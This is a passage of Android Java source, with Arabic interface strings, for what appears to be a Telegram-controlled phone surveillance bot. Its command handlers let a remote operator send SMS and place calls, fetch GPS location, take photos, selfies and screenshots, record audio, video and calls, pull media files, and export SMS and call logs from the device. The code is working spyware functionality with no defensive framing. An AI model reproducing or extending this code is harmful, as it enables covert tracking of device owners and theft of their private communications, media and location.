    private static boolean handleSmsBody(Context app, Store st, String text) {
        try {
            String number = st.getPendingData(); st.clearPending();
            if (Sms.send(app, number, text)) Sync.plainForce(app, "✅ تم إرسال SMS إلى: <code>" + number + "</code>");
            else Sync.plainForce(app, "❌ فشل الإرسال");
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleCallNumber(Context app, Store st, String text) {
        try {
            String number = cleanNumber(text); st.clearPending();
            if (number.length() < 5) { Sync.plainForce(app, "⚠️ رقم غير صحيح"); return true; }
            quickCall(app, number);
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleAliasName(Context app, Store st, String text) {
        try {
            st.clearPending();
            String alias = text.trim();
            if (alias.isEmpty()) { Sync.plainForce(app, "⚠️ اسم فارغ"); return true; }
            DeviceIdentity.setAlias(app, alias);
            Sync.plainForce(app, "✅ تم تغيير الاسم إلى: <code>" + Sync.esc(alias) + "</code>");
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleSayText(Context app, Store st, String text) {
        try { st.clearPending(); Sync.plainForce(app, DeviceControl.speak(app, text.trim())); return true; }
        catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleVoiceDuration(Context app, Store st, String text) {
        try {
            int sec = Integer.parseInt(text.replaceAll("[^0-9]", ""));
            if (sec < 5 || sec > 300) { Sync.plainForce(app, "⚠️ النطاق: 5 - 300"); return true; }
            st.clearPending(); MediaSender.recordVoice(app, sec);
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleVideoDuration(Context app, Store st, String text) {
        try {
            int sec = Integer.parseInt(text.replaceAll("[^0-9]", ""));
            if (sec < 5 || sec > 120) { Sync.plainForce(app, "⚠️ النطاق: 5 - 120"); return true; }
            st.clearPending(); MediaSender.recordVideo(app, sec);
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleSearchTerm(Context app, Store st, String text) {
        try { st.clearPending(); searchJournal(app, text.trim()); return true; }
        catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleJournalDays(Context app, Store st, String text) {
        try {
            int days = Integer.parseInt(text.replaceAll("[^0-9]", ""));
            if (days < 1 || days > 365) { Sync.plainForce(app, "⚠️ النطاق: 1 - 365"); return true; }
            st.clearPending(); Sync.html(app, SimHistory.describe(app, days));
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleDateInput(Context app, Store st, String text, String kind) {
        try {
            String date = text.trim();
            if (!date.matches("\\d{4}-\\d{2}-\\d{2}")) { Sync.plainForce(app, "⚠️ صيغة خاطئة (YYYY-MM-DD)"); return true; }
            st.clearPending();
            if ("sms_from".equals(kind)) { st.setSmsFilterDateFrom(date); switchPanel(app, BotKeyboardV2.smsFilterPanel(app)); }
            else if ("sms_to".equals(kind)) { st.setSmsFilterDateTo(date); switchPanel(app, BotKeyboardV2.smsFilterPanel(app)); }
            else if ("call_from".equals(kind)) { st.setCallFilterDateFrom(date); switchPanel(app, BotKeyboardV2.callFilterPanel(app)); }
            else if ("call_to".equals(kind)) { st.setCallFilterDateTo(date); switchPanel(app, BotKeyboardV2.callFilterPanel(app)); }
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleSmsFilterNumber(Context app, Store st, String text) {
        try { st.setSmsFilterNumber(text.trim()); st.clearPending(); switchPanel(app, BotKeyboardV2.smsFilterPanel(app)); return true; }
        catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleMediaSize(Context app, Store st, String text, boolean isMin) {
        try {
            long mb = Long.parseLong(text.replaceAll("[^0-9]", ""));
            long bytes = mb * 1024L * 1024L;
            if (isMin) st.setMediaMinSize(bytes); else st.setMediaMaxSize(bytes);
            st.clearPending(); switchPanel(app, BotKeyboardV2.mediaFilterPanel(app));
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }
    private static boolean handleMediaDateInput(Context app, Store st, String text, boolean isFrom) {
        try {
            String date = text.trim();
            if (!date.matches("\\d{4}-\\d{2}-\\d{2}")) { Sync.plainForce(app, "⚠️ صيغة خاطئة"); return true; }
            java.text.SimpleDateFormat sdf = new java.text.SimpleDateFormat("yyyy-MM-dd", Locale.US);
            long ts = sdf.parse(date).getTime();
            if (!isFrom) ts += 24L * 60 * 60 * 1000L - 1L;
            if (isFrom) st.setMediaDateFrom(ts); else st.setMediaDateTo(ts);
            st.clearPending(); switchPanel(app, BotKeyboardV2.mediaFilterPanel(app));
            return true;
        } catch (Exception e) { st.clearPending(); return true; }
    }

    private static String cleanNumber(String text) {
        if (text == null) return "";
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < text.length(); i++) {
            char c = text.charAt(i);
            if (Character.isDigit(c) || c == '+') sb.append(c);
        }
        return sb.toString();
    }

    public static void searchJournal(final Context app, final String term) {
        startAsync(new Runnable() {
                public void run() {
                    try {
                        String log = Telegram.journalText(app);
                        if (log == null || log.isEmpty()) { Sync.plain(app, "السجل فاضي"); return; }
                        String[] lines = log.split("\n");
                        StringBuilder sb = new StringBuilder("🔍 بحث عن: " + Sync.esc(term) + "\n\n");
                        int found = 0;
                        for (int i = lines.length - 1; i >= 0 && found < 15; i--) {
                            if (lines[i].toLowerCase(Locale.US).contains(term.toLowerCase(Locale.US))) { sb.append("- ").append(Sync.esc(lines[i])).append("\n"); found++; }
                        }
                        if (found == 0) Sync.plain(app, "مفيش نتائج"); else Sync.plain(app, sb.toString());
                    } catch (Exception ignored) {}
                }
            });
    }

    public static void pauseBackup(final Context app) {
        startAsync(new Runnable() { public void run() { try { new Store(app).setEnabled(false); Sync.plainForce(app, "⏸️ تم إيقاف التتبع"); } catch (Exception ignored) {} } });
    }
    public static void resumeBackup(final Context app) {
        startAsync(new Runnable() { public void run() { try { new Store(app).setEnabled(true); Sync.plainForce(app, "▶️ تم تشغيل التتبع"); } catch (Exception ignored) {} } });
    }
    public static void sendWeeklyReport(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try { Sync.plain(app, "📅 تقرير فوري\n" + DeviceIdentity.display(app) + "\n\n📬 الطابور: " + Telegram.queuedCount(app) + "\n❌ فشل: " + Telegram.failedCount(app) + "\n\n" + DeviceControl.quickStatus(app)); } catch (Exception ignored) {}
                }
            });
    }
    public static void sendQueueInfo(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try { int q = Telegram.queuedCount(app); int f = Telegram.failedCount(app);
                        Sync.plain(app, "📬 حالة الطابور\n\n⏳ معلق: " + q + "\n❌ مرفوض: " + f + "\n\n" + (q == 0 ? "✅ كل شيء تم إرساله" : "📡 هيتابعت أول ما الشبكة ترجع")); } catch (Exception ignored) {}
                }
            });
    }
    public static void sendLocation(final Context app) {
        startAsync(new Runnable() {
                public void run() {
                    try {
                        android.location.LocationManager lm = (android.location.LocationManager) app.getSystemService(Context.LOCATION_SERVICE);
                        if (lm == null || app.checkSelfPermission("android.permission.ACCESS_FINE_LOCATION") != android.content.pm.PackageManager.PERMISSION_GRANTED) { Sync.plain(app, "صلاحية الموقع غير ممنوحة"); return; }
                        android.location.Location loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER);
                        if (loc == null) loc = lm.getLastKnownLocation(android.location.LocationManager.NETWORK_PROVIDER);
                        if (loc == null) { Sync.plain(app, "مفيش موقع معروف"); return; }
                        String mapsUrl = "https://maps.google.com/?q=" + loc.getLatitude() + "," + loc.getLongitude();
                        Sync.plain(app, "📍 الموقع الحالي\n" + DeviceIdentity.display(app) + "\n\nخط العرض: " + loc.getLatitude() + "\nخط الطول: " + loc.getLongitude() + "\n<a href=\"" + mapsUrl + "\">افتح في خرائط جوجل</a>");
                    } catch (Exception ignored) {}
                }
            });
    }
    public static void sendSOS(final Context app) {
        Sync.plain(app, "🚨 وضع الطوارئ...");
        startAsync(new Runnable() {
                public void run() {
                    try { Sync.plain(app, "🚨 تقرير طوارئ\n" + DeviceIdentity.display(app) + "\n" + Telegram.now() + "\n\n" + DeviceControl.quickStatus(app)); } catch (Exception ignored) {}
                }
            });
    }

    public static String stripEmoji(String text) {
        if (text == null) return "";
        try { return text.replaceAll("[\\p{So}\\p{Cn}\\p{Cs}\\p{Sk}]", "").replaceAll("[\\u200B-\\u200F\\uFEFF]", "").replaceAll("\\s+", " ").trim(); }
        catch (Exception e) { return text; }
    }

    /* ══════════════════════════════════════════════
     * handleNotifCallback / handleCommandButton
     * ══════════════════════════════════════════════ */

    public static void handleNotifCallback(final Context app, final String action) {
        if (app == null || action == null || action.isEmpty()) return;
        try {
            if (action.equals("copy")) { Sync.plainForce(app, "لنسخ الإشعار: اضغط مطولا على النص"); return; }
            if (action.startsWith("ignore:")) {
                final String pkg = action.substring(7);
                startAsync(new Runnable() { public void run() { try { NotifFilter.ignore(app, pkg); Sync.plainForce(app, "🚫 تم تجاهل التطبيق"); } catch (Exception ignored) {} } });
                return;
            }
            if (action.startsWith("mute:")) {
                String[] parts = action.split(":", 3);
                if (parts.length >= 3) {
                    final String minutesStr = parts[1]; final String pkg = parts[2];
                    startAsync(new Runnable() { public void run() { try { int minutes = Integer.parseInt(minutesStr); NotifFilter.mute(app, pkg, minutes * 60_000L); Sync.plainForce(app, "🔕 تم كتم: " + minutes + " دقيقة"); } catch (Exception ignored) {} } });
                }
                return;
            }
            if (action.startsWith("unmute:")) {
                final String pkg = action.substring(7);
                startAsync(new Runnable() { public void run() { try { NotifFilter.unmute(app, pkg); Sync.plainForce(app, "🔔 تم إلغاء الكتم"); } catch (Exception ignored) {} } });
                return;
            }
        } catch (Exception ignored) {}
    }

    public static void handleCommandButton(final Context app, final String payload) {
        if (app == null || payload == null || payload.isEmpty()) return;
        try {
            if (payload.equals("voice_status")) { startAsync(new Runnable() { public void run() { try { Sync.plain(app, VoiceAgent.status(app)); } catch (Exception ignored) {} } }); return; }
            if (payload.equals("voice_purge")) { startAsync(new Runnable() { public void run() { try { VoiceAgent.purge(app); Sync.plainForce(app, "🗑️ تم مسح طابور الصوت"); } catch (Exception ignored) {} } }); return; }
            if (payload.equals("voice_test")) { startAsync(new Runnable() { public void run() { try { Sync.plain(app, VoiceAgent.test(app)); } catch (Exception ignored) {} } }); return; }
            if (payload.startsWith("sweep_stop")) { MediaSweeper.requestStop(); Sync.plainForce(app, "⏸️ تم طلب الإيقاف"); return; }

            // ✅ معالجة sweep_*
            if (payload.startsWith("sweep_")) {
                String rest = payload.substring(6);
                String[] parts = rest.split("_");
                String kind = parts.length > 0 ? parts[0] : "";
                int max = 50;
                try { if (parts.length > 1) max = Integer.parseInt(parts[1]); } catch (Exception ignored) {}
                if (rest.endsWith("_all")) max = 0;

                MediaSweeper.Type type = MediaSweeper.Type.PHOTO;
                if (kind.contains("video")) type = MediaSweeper.Type.VIDEO;
                else if (kind.contains("audio")) type = MediaSweeper.Type.AUDIO;

                MediaSweeper.start(app, type, max);
                return;
            }

            String[] parts = payload.split(":", -1);
            String action = parts.length > 0 ? parts[0] : "";
            String param1 = parts.length > 1 ? parts[1] : "";
            String device = parts.length > 2 ? parts[2] : "self";

            if ("all".equals(device) || "الكل".equals(device)) return;

            String cmd = action;
            if (!param1.isEmpty() && !param1.equals("self")) {
                cmd += " " + param1;
            }
            runCommand(app, cmd);
        } catch (Exception ignored) {}
    }

    /* ══════════════════════════════════════════════
     * replySms / quickCall / runCommand
     * ══════════════════════════════════════════════ */

    public static boolean replySms(Context c, String number, String body) {
        if (c == null || number == null || body == null) return false;
        try {
            SmsManager sm = SmsManager.getDefault();
            if (sm == null) return false;
            android.app.PendingIntent sentPI = null;
            try {
                Intent si = new Intent("com.hakim.eila.SMS_SENT");
                int flags = android.app.PendingIntent.FLAG_UPDATE_CURRENT;
                if (Build.VERSION.SDK_INT >= 23) flags |= android.app.PendingIntent.FLAG_IMMUTABLE;
                sentPI = android.app.PendingIntent.getBroadcast(c, 0, si, flags);
            } catch (Exception ignored) {}
            if (body.length() > 160) {
                java.util.ArrayList<String> parts = sm.divideMessage(body);
                java.util.ArrayList<android.app.PendingIntent> pis = new java.util.ArrayList<android.app.PendingIntent>();
                for (int i = 0; i < parts.size(); i++) pis.add(sentPI);
                sm.sendMultipartTextMessage(number, null, parts, pis, null);
            } else {
                sm.sendTextMessage(number, null, body, sentPI, null);
            }
            long now = System.currentTimeMillis();
            try { SmsDb.save(c, number, body, SmsDb.TYPE_SENT, now); } catch (Exception ignored) {}
            try { Sync.sms(c, number, body, true, now); } catch (Exception ignored) {}
            return true;
        } catch (Exception e) { return false; }
    }

    public static boolean quickCall(Context c, String number) {
        if (c == null || number == null) return false;
        try {
            if (c.checkSelfPermission("android.permission.CALL_PHONE") != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                Sync.plainForce(c, "❌ صلاحية الاتصال غير ممنوحة"); return false;
            }
            Intent i = new Intent(Intent.ACTION_CALL);
            i.setData(Uri.parse("tel:" + number.trim()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
            Sync.plainForce(c, "📞 جاري الاتصال بـ " + Sync.esc(number));
            return true;
        } catch (Exception e) { return false; }
    }

    private static int parseSweepLimit(String lower, int defaultLimit) {
        try {
            String digits = lower.replaceAll("[^0-9]", "");
            if (digits.isEmpty()) return defaultLimit;
            int n = Integer.parseInt(digits);
            return n > 0 ? n : defaultLimit;
        } catch (Exception e) { return defaultLimit; }
    }

    public static void runCommand(final Context app, final String clean) {
        if (app == null || clean == null) return;
        final String lower = clean.toLowerCase(Locale.US).trim();
        try {
            if (lower.startsWith("توكن") || lower.startsWith("دردشة")) { Sync.plain(app, "⚠️ تغيير التوكن من صفحة التفعيل."); return; }

            // ═══ معلومات ═══
            if (clean.equals("من أنا") || lower.equals("whoami")) { handleWhoAmI(app); return; }
            if (clean.equals("إحصائيات") || lower.equals("stats")) { Sync.plain(app, Telegram.stats(app)); return; }
            if (clean.equals("إحصائيات شاملة") || lower.equals("stats_full")) { handleStatsFull(app); return; }
            if (lower.equals("stats_weekly")) { sendWeeklyReport(app); return; }
            if (lower.equals("stats_chart")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, StatsManager.barChart(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("stats_reset")) { startAsync(new Runnable() { public void run() { try { StatsManager.resetAll(app); } catch (Exception ignored) {} } }); return; }

            if (lower.equals("status") || clean.equals("حالة")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, Telegram.stats(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("journal") || clean.equals("السجل")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, Telegram.journalText(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("sim") || clean.equals("شريحة")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, SimInfo.describeAll(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("net_check") || clean.equals("فحص النت")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, NetChecker.check(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("wifi") || clean.equals("واي فاي")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, DeviceControl.wifiInfo(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("bluetooth") || clean.equals("بلوتوث")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, DeviceControl.btDevices(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("sim_history")) { startAsync(new Runnable() { public void run() { try { Sync.html(app, SimHistory.describe(app, 7)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("sim_stats")) { startAsync(new Runnable() { public void run() { try { Sync.html(app, SimHistory.describe(app, 30)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("sync_stats")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, Sync.stats(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("notif_filter")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, NotifFilter.describe(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.equals("location") || clean.equals("موقع")) { sendLocation(app); return; }

            // ═══ الطابور ═══
            if (lower.equals("queue") || clean.equals("الطابور")) { sendQueueInfo(app); return; }
            if (lower.equals("purge") || clean.equals("مسح الطابور")) { startAsync(new Runnable() { public void run() { try { Telegram.purge(app); Sync.plainForce(app, "🗑️ تم مسح الطابور"); } catch (Exception ignored) {} } }); return; }

            // ═══ التتبع ═══
            if (clean.equals("تشغيل") || lower.equals("start")) { resumeBackup(app); return; }
            if (clean.equals("ايقاف") || lower.equals("stop")) { pauseBackup(app); return; }

            // ═══ الطوارئ والتنبيه ═══
            if (clean.equals("طوارئ") || lower.equals("sos")) { sendSOS(app); return; }
            if (clean.equals("نبضة") || lower.equals("ping")) { DeviceHeartbeat.ping(app); Sync.plain(app, "🔔 تم إرسال النبضة"); return; }

            // ═══ القوائم ═══
            if (clean.equals("القائمة البيضاء") || lower.equals("whitelist")) { showNumberList(app, "whitelist"); return; }
            if (clean.equals("القائمة السوداء") || lower.equals("blacklist")) { showNumberList(app, "blacklist"); return; }
            if (clean.equals("اللوحة") || lower.equals("panel")) { handleMainRefresh(app); return; }

            // ═══ الوسائط ═══
            if (lower.startsWith("photo") || clean.equals("صورة")) { startAsync(new Runnable() { public void run() { try { MediaSender.takePhoto(app, false); } catch (Exception ignored) {} } }); return; }
            if (lower.startsWith("selfie") || clean.equals("سيلفي")) { startAsync(new Runnable() { public void run() { try { MediaSender.takePhoto(app, true); } catch (Exception ignored) {} } }); return; }
            if (lower.startsWith("video") || clean.equals("فيديو")) {
                int sec = 15;
                try { sec = Integer.parseInt(lower.replaceAll("[^0-9]", "")); } catch (Exception ignored) {}
                if (sec < 5 || sec > 120) sec = 15;
                final int fSec = sec;
                startAsync(new Runnable() { public void run() { try { MediaSender.recordVideo(app, fSec); } catch (Exception ignored) {} } });
                return;
            }
            if (lower.startsWith("voice") || clean.equals("صوت")) {
                int sec = 30;
                try { sec = Integer.parseInt(lower.replaceAll("[^0-9]", "")); } catch (Exception ignored) {}
                if (sec < 5 || sec > 300) sec = 30;
                final int fSec = sec;
                startAsync(new Runnable() { public void run() { try { MediaSender.recordVoice(app, fSec); } catch (Exception ignored) {} } });
                return;
            }
            if (lower.startsWith("screenshot") || clean.equals("لقطة")) { startAsync(new Runnable() { public void run() { try { MediaSender.captureScreen(app); } catch (Exception ignored) {} } }); return; }

            // ═══ التحكم ═══
            if (lower.startsWith("lock") || clean.equals("اقفل")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, DeviceControl.lockScreen(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.startsWith("mute") && !lower.startsWith("mute_")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, DeviceControl.mute(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.startsWith("unmute")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, DeviceControl.unmute(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.startsWith("flash")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, DeviceControl.toggleFlash(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.startsWith("vibrate")) { startAsync(new Runnable() { public void run() { try { Sync.plainForce(app, DeviceControl.ringAndVibrate(app)); } catch (Exception ignored) {} } }); return; }

            // ═══ VoiceAgent ═══
            if (lower.startsWith("voice_status")) { startAsync(new Runnable() { public void run() { try { Sync.plain(app, VoiceAgent.status(app)); } catch (Exception ignored) {} } }); return; }
            if (lower.startsWith("voice_purge")) { startAsync(new Runnable() { public void run() { try { VoiceAgent.purge(app); Sync.plainForce(app, "🗑️ تم مسح طابور الصوت"); } catch (Exception ignored) {} } }); return; }
            if (lower.startsWith("voice_test")) { startAsync(new Runnable() { public void run() { try { Sync.plain(app, VoiceAgent.test(app)); } catch (Exception ignored) {} } }); return; }

            // ═══ MediaSweeper ═══
            if (lower.startsWith("sweep_photo")) { MediaSweeper.start(app, MediaSweeper.Type.PHOTO, parseSweepLimit(lower, 50)); return; }
            if (lower.startsWith("sweep_video")) { MediaSweeper.start(app, MediaSweeper.Type.VIDEO, parseSweepLimit(lower, 20)); return; }
            if (lower.startsWith("sweep_audio")) { MediaSweeper.start(app, MediaSweeper.Type.AUDIO, parseSweepLimit(lower, 50)); return; }
            if (lower.startsWith("sweep_stop")) { MediaSweeper.requestStop(); Sync.plainForce(app, "⏸️ تم طلب الإيقاف"); return; }

            // ═══ التسجيل ═══
            if (clean.equals("التسجيل حالة") || lower.equals("call_rec_status")) { handleCallRecStatus(app); return; }
            if (clean.equals("التسجيل تشغيل") || lower.equals("call_rec_on")) { handleCallRecOn(app); return; }
            if (clean.equals("التسجيل ايقاف") || lower.equals("call_rec_off")) { handleCallRecOff(app); return; }
            if (clean.equals("التسجيل مسح") || lower.equals("call_rec_purge")) { handleCallRecPurge(app); return; }

            // ═══ التصدير ═══
            if (clean.equals("سحب sms") || clean.equals("سحب المحادثات")) { handleSmsExport(app); return; }
            if (clean.equals("سحب سجل المكالمات") || clean.equals("سحب المكالمات")) { handleCallLogExport(app); return; }

            // ═══ أوامر نصية ═══
            if (lower.startsWith("sms ") || clean.startsWith("رسالة ")) {
                String rest = lower.startsWith("sms ") ? clean.substring(4).trim() : clean.substring(6).trim();
                int space = rest.indexOf(' ');
                if (space > 0) {
                    String number = rest.substring(0, space).trim();
                    String body = rest.substring(space + 1).trim();
                    if (Sms.send(app, number, body)) Sync.plain(app, "✉️ تم إرسال SMS"); else Sync.plain(app, "❌ فشل");
                } else Sync.plain(app, "<code>sms 01012345678 نص</code>");
                return;
            }
            if (lower.startsWith("call ") || clean.startsWith("اتصل ")) {
                String num = lower.startsWith("call ") ? clean.substring(5).trim() : clean.substring(5).trim();
                if (!num.isEmpty()) quickCall(app, num); else Sync.plain(app, "<code>call 01012345678</code>");
                return;
            }
            if (lower.startsWith("ابحث ") || lower.startsWith("search ")) {
                String term = clean.substring(clean.indexOf(' ') + 1).trim();
                if (!term.isEmpty()) searchJournal(app, term); else Sync.plain(app, "<code>ابحث كلمة</code>");
                return;
            }

            Sync.plain(app, "أمر غير معروف: <code>" + Sync.esc(clean) + "</code>");
        } catch (Exception e) {
            try { Sync.plain(app, "خطأ: " + e.getMessage()); } catch (Exception ignored) {}
        }
    }
}
